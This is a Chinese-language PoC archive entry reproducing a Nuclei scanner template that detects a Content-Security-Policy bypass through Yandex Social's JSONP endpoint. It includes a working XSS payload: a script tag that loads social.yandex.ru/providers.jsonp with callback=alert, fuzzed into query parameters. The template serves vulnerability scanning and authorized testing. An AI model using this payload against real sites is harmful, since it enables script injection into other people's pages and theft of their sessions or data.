---
title: 'yandex-social-csp-bypass: Content-Security-Policy Bypass - Yandex Social'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Yandex Social
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandex-social-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/ES5V8BHEREm1IU15QLyjpZExhqyZt6h33-IAUeANiYD41p5ofOl6EYo0ph3PONvfqiEj0HLG2O1kGVnQzDLElGwpgiWUV13E3QdUJhMn4Lw0YFHT3Xis
references:
- https://blog.deteact.com/csp-bypass/
- https://blog.deteact.ru/csp-bypass/
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# yandex-social-csp-bypass: Content-Security-Policy Bypass - Yandex Social

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ES5V8BHEREm1IU15QLyjpZExhqyZt6h33-IAUeANiYD41p5ofOl6EYo0ph3PONvfqiEj0HLG2O1kGVnQzDLElGwpgiWUV13E3QdUJhMn4Lw0YFHT3Xis) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Yandex Social
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yandex-social-csp-bypass

info:
  name: Content-Security-Policy Bypass - Yandex Social
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yandex-social,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "yandex.ru"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yandex_social_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://social.yandex.ru/providers.jsonp?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yandex_social_csp_xss == true"
# digest: 4a0a00473045022100c5e6f2f6d463742e963cfc33dda41383f6c8ae0fa9bb74f5b34c0eb0ee15e7eb022048733199a68abb94e8ebecea882ecabe07a6769aab628651b57fa505c439866d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yandex-social-csp-bypass-content-security-policy-bypass-yandex-social.yaml`](../../pocs/2025/2025_yandex-social-csp-bypass-content-security-policy-bypass-yandex-social.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandex-social-csp-bypass.yaml
- https://blog.deteact.com/csp-bypass/
- https://blog.deteact.ru/csp-bypass/
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
